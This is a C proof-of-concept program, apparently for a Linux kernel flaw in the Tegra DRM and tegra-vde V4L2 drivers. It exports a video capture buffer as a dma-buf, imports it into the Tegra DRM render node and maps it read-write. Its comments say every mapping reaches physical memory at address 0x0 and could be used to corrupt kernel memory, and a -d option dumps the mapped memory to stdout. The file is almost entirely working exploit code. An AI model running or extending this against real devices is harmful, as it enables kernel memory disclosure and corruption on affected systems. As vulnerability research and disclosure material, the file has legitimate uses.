#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdbool.h>
#include <errno.h>
#include <fcntl.h>
#include <glob.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <linux/types.h>
#include <linux/videodev2.h>

/* Minimal DRM UAPI copies, so this builds without libdrm headers. */
#define DRM_IOCTL_BASE 'd'
#define DRM_IOW(nr, type) _IOW(DRM_IOCTL_BASE, nr, type)
#define DRM_IOWR(nr, type) _IOWR(DRM_IOCTL_BASE, nr, type)

struct drm_version {
	int version_major, version_minor, version_patchlevel;
	__kernel_size_t name_len; char *name;
	__kernel_size_t date_len; char *date;
	__kernel_size_t desc_len; char *desc;
};

#define DRM_IOCTL_VERSION DRM_IOWR(0x00, struct drm_version)

struct drm_gem_close { __u32 handle; __u32 pad; };
#define DRM_IOCTL_GEM_CLOSE DRM_IOW(0x09, struct drm_gem_close)

struct drm_prime_handle { __u32 handle; __u32 flags; __s32 fd; };
#define DRM_IOCTL_PRIME_FD_TO_HANDLE DRM_IOWR(0x2e, struct drm_prime_handle)

#define DRM_COMMAND_BASE 0x40
struct drm_tegra_gem_mmap { __u32 handle; __u32 pad; __u64 offset; };
#define DRM_IOCTL_TEGRA_GEM_MMAP \
	DRM_IOWR(DRM_COMMAND_BASE + 0x01, struct drm_tegra_gem_mmap)

#define CAP_TYPE V4L2_BUF_TYPE_VIDEO_CAPTURE_MPLANE
#define OUT_TYPE V4L2_BUF_TYPE_VIDEO_OUTPUT_MPLANE

#define PATTERN 0xA5

static uint64_t fnv1a(const void *p, size_t n)
{
	const unsigned char *b = p;
	uint64_t h = 1469598103934665603ULL;

	for (size_t i = 0; i < n; i++) {
		h ^= b[i];
		h *= 1099511628211ULL;
	}
	return h;
}

/*
 * Print @len bytes at @p to stdout in the same format as `hexdump -C`:
 * 16 bytes per line, runs of identical full lines collapsed to "*", and
 * a final line holding the total length.
 */
static void asciidump(const void *p, size_t len)
{
	const unsigned char *b = p;
	int skipping = 0;
	size_t off, i, n;

	for (off = 0; off < len; off += 16) {
		n = len - off < 16 ? len - off : 16;

		if (off && n == 16 && !memcmp(b + off, b + off - 16, 16)) {
			if (!skipping)
				printf("*\n");
			skipping = 1;
			continue;
		}
		skipping = 0;

		printf("%08zx ", off);
		for (i = 0; i < 16; i++) {
			if (i == 8)
				putchar(' ');
			if (i < n)
				printf(" %02x", b[off + i]);
			else
				printf("   ");
		}
		printf("  |");
		for (i = 0; i < n; i++) {
			unsigned char c = b[off + i];

			putchar(c >= 0x20 && c <= 0x7e ? c : '.');
		}
		printf("|\n");
	}

	if (len)
		printf("%08zx\n", len);
}

static int xioctl(int fd, unsigned long req, void *arg)
{
	int ret;

	do {
		ret = ioctl(fd, req, arg);
	} while (ret < 0 && errno == EINTR);

	return ret;
}

#define die(fmt, ...) do { \
	fprintf(stderr, "error: " fmt ": %s\n", ##__VA_ARGS__, strerror(errno)); \
	exit(1); \
} while (0)

/* Open the first device matching @pattern whose driver name is @name. */
static int open_by_name(const char *pattern, const char *name, int is_drm,
			char *path, size_t path_len)
{
	glob_t g;
	size_t i;
	int fd = -1;

	if (glob(pattern, 0, NULL, &g))
		return -1;

	for (i = 0; i < g.gl_pathc && fd < 0; i++) {
		char drv[64] = "";
		int f = open(g.gl_pathv[i], O_RDWR | O_CLOEXEC);

		if (f < 0)
			continue;

		if (is_drm) {
			struct drm_version v = {
				.name = drv, .name_len = sizeof(drv) - 1,
			};

			if (xioctl(f, DRM_IOCTL_VERSION, &v))
				drv[0] = '\0';
		} else {
			struct v4l2_capability cap = { 0 };

			if (!xioctl(f, VIDIOC_QUERYCAP, &cap))
				snprintf(drv, sizeof(drv), "%s",
					 (char *)cap.driver);
		}

		if (!strcmp(drv, name)) {
			fd = f;
			snprintf(path, path_len, "%s", g.gl_pathv[i]);
		} else {
			close(f);
		}
	}

	globfree(&g);
	return fd;
}

static int open_dev(const char *user_path, const char *pattern,
		    const char *name, int is_drm, char *path, size_t path_len)
{
	int fd;

	if (user_path) {
		snprintf(path, path_len, "%s", user_path);
		fd = open(user_path, O_RDWR | O_CLOEXEC);
		if (fd < 0)
			die("open %s", user_path);
		return fd;
	}

	fd = open_by_name(pattern, name, is_drm, path, path_len);
	if (fd < 0) {
		errno = ENODEV;
		die("no %s device found (%s)", name, pattern);
	}
	return fd;
}

int main(int argc, char **argv)
{
	const char *vpath_arg = NULL, *rpath_arg = NULL;
	unsigned int width = 1280, height = 720;
	char vpath[256], rpath[256];
	struct v4l2_plane planes[VIDEO_MAX_PLANES];
	struct v4l2_requestbuffers req;
	struct v4l2_format fmt;
	struct v4l2_buffer buf;
	int dmabuf[VIDEO_MAX_PLANES];
	__u32 handle[VIDEO_MAX_PLANES];
	unsigned int i, nplanes;
	int vfd, rfd, opt;
	bool dump = false;

	while ((opt = getopt(argc, argv, "v:r:s:hd")) != -1) {
		switch (opt) {
		case 'v':
			vpath_arg = optarg;
			break;
		case 'r':
			rpath_arg = optarg;
			break;
		case 's':
			if (sscanf(optarg, "%ux%u", &width, &height) != 2) {
				fprintf(stderr, "bad size '%s'\n", optarg);
				return 1;
			}
			break;
		case 'd':
			dump = true;
			break;
		default:
			fprintf(stderr,
				"usage: %s [-v /dev/videoN] [-r /dev/dri/renderDN] [-s WxH]\n",
				argv[0]);
			return opt == 'h' ? 0 : 1;
		}
	}

	vfd = open_dev(vpath_arg, "/dev/video*", "tegra-vde", 0,
		       vpath, sizeof(vpath));
	rfd = open_dev(rpath_arg, "/dev/dri/renderD*", "tegra", 1,
		       rpath, sizeof(rpath));
	fprintf(stderr, "V4L2 device: %s\nDRM render node: %s\n", vpath, rpath);

	/*
	 * The decoded (CAPTURE) format is derived from the coded (OUTPUT)
	 * format, so set the coded resolution first.
	 */
	memset(&fmt, 0, sizeof(fmt));
	fmt.type = OUT_TYPE;
	fmt.fmt.pix_mp.pixelformat = V4L2_PIX_FMT_H264_SLICE;
	fmt.fmt.pix_mp.width = width;
	fmt.fmt.pix_mp.height = height;
	if (xioctl(vfd, VIDIOC_S_FMT, &fmt))
		die("VIDIOC_S_FMT(OUTPUT)");

	memset(&fmt, 0, sizeof(fmt));
	fmt.type = CAP_TYPE;
	if (xioctl(vfd, VIDIOC_G_FMT, &fmt))
		die("VIDIOC_G_FMT(CAPTURE)");

	nplanes = fmt.fmt.pix_mp.num_planes;
	fprintf(stderr, "CAPTURE format: %.4s %ux%u, %u plane(s)\n",
	       (char *)&fmt.fmt.pix_mp.pixelformat,
	       fmt.fmt.pix_mp.width, fmt.fmt.pix_mp.height, nplanes);
	for (i = 0; i < nplanes; i++)
		fprintf(stderr, "  plane %u: sizeimage=%u bytesperline=%u\n", i,
		       fmt.fmt.pix_mp.plane_fmt[i].sizeimage,
		       fmt.fmt.pix_mp.plane_fmt[i].bytesperline);

	memset(&req, 0, sizeof(req));
	req.type = CAP_TYPE;
	req.memory = V4L2_MEMORY_MMAP;
	req.count = 1;
	if (xioctl(vfd, VIDIOC_REQBUFS, &req))
		die("VIDIOC_REQBUFS");
	if (req.count < 1) {
		errno = ENOMEM;
		die("VIDIOC_REQBUFS returned no buffers");
	}

	memset(&buf, 0, sizeof(buf));
	memset(planes, 0, sizeof(planes));
	buf.type = CAP_TYPE;
	buf.memory = V4L2_MEMORY_MMAP;
	buf.index = 0;
	buf.m.planes = planes;
	buf.length = VIDEO_MAX_PLANES;
	if (xioctl(vfd, VIDIOC_QUERYBUF, &buf))
		die("VIDIOC_QUERYBUF");
	nplanes = buf.length;

	for (i = 0; i < nplanes; i++) {
		void *p = mmap(NULL, planes[i].length, PROT_READ | PROT_WRITE,
			       MAP_SHARED, vfd, planes[i].m.mem_offset);
		if (p == MAP_FAILED)
			die("mmap plane %u", i);
		memset(p, PATTERN, planes[i].length);
		fprintf(stderr, "plane %u: v4l2 digest %016llx\n", i,
			(unsigned long long)fnv1a(p, planes[i].length));
		munmap(p, planes[i].length);
	}


	for (i = 0; i < nplanes; i++) {
		struct v4l2_exportbuffer exp = {
			.type = CAP_TYPE,
			.index = 0,
			.plane = i,
			.flags = O_RDWR | O_CLOEXEC,
		};
		struct drm_prime_handle prime = { 0 };

		if (xioctl(vfd, VIDIOC_EXPBUF, &exp))
			die("VIDIOC_EXPBUF(plane %u)", i);
		dmabuf[i] = exp.fd;

		prime.fd = dmabuf[i];
		if (xioctl(rfd, DRM_IOCTL_PRIME_FD_TO_HANDLE, &prime))
			die("DRM_IOCTL_PRIME_FD_TO_HANDLE(plane %u)", i);
		handle[i] = prime.handle;

		fprintf(stderr,
			"plane %u: length=%u dmabuf fd=%d -> GEM handle %u\n",
			i, planes[i].length, dmabuf[i], handle[i]);
	}

	/*
	 * Importing the same dma-buf again must return the same GEM handle
	 * (the DRM core caches imports per file).
	 */
	for (i = 0; i < nplanes; i++) {
		struct drm_prime_handle prime = { .fd = dmabuf[i] };

		if (xioctl(rfd, DRM_IOCTL_PRIME_FD_TO_HANDLE, &prime))
			die("re-import plane %u", i);
		if (prime.handle != handle[i]) {
			fprintf(stderr,
				"error: re-import of plane %u gave handle %u, expected %u\n",
				i, prime.handle, handle[i]);
			return 1;
		}
	}

	/*
	 * Map the first page of each imported buffer for CPU access through
	 * the Tegra DRM node and print its FNV-1a digest. The mapping is
	 * read-only; a rejected mmap is reported, not treated as fatal.
	 */
	for (i = 0; i < nplanes; i++) {
		struct drm_tegra_gem_mmap gm = { .handle = handle[i] };
		void *p;

		if (xioctl(rfd, DRM_IOCTL_TEGRA_GEM_MMAP, &gm)) {
			fprintf(stderr,
				"plane %u: DRM_IOCTL_TEGRA_GEM_MMAP failed: %s\n",
				i, strerror(errno));
			continue;
		}

		/* Map with PROT_WRITE, if we wanted we can corrupt kernel mem
		 * (but we don't in this PoC).
		 */
		p = mmap(NULL, planes[i].length, PROT_READ | PROT_WRITE, MAP_SHARED, rfd, gm.offset);
		if (p == MAP_FAILED) {
			fprintf(stderr,
				"plane %u: mmap(offset=0x%llx) failed: %s\n", i,
				(unsigned long long)gm.offset, strerror(errno));
			continue;
		}

		fprintf(stderr, "plane %u: drm digest %016llx\n", i,
		       (unsigned long long)fnv1a(p, planes[i].length));
		/*
		 * Every mapping maps physical memory 0x0. Dump the largest one.
		 */
		if (i == 0 && dump)
			asciidump(p, planes[i].length);
		munmap(p, planes[i].length);
	}

	for (i = 0; i < nplanes; i++) {
		struct drm_gem_close gc = { .handle = handle[i] };

		if (xioctl(rfd, DRM_IOCTL_GEM_CLOSE, &gc))
			die("DRM_IOCTL_GEM_CLOSE(%u)", handle[i]);
		close(dmabuf[i]);
	}

	memset(&req, 0, sizeof(req));
	req.type = CAP_TYPE;
	req.memory = V4L2_MEMORY_MMAP;
	req.count = 0;
	if (xioctl(vfd, VIDIOC_REQBUFS, &req))
		die("VIDIOC_REQBUFS(0)");

	close(rfd);
	close(vfd);
	printf("OK\n");
	return 0;
}
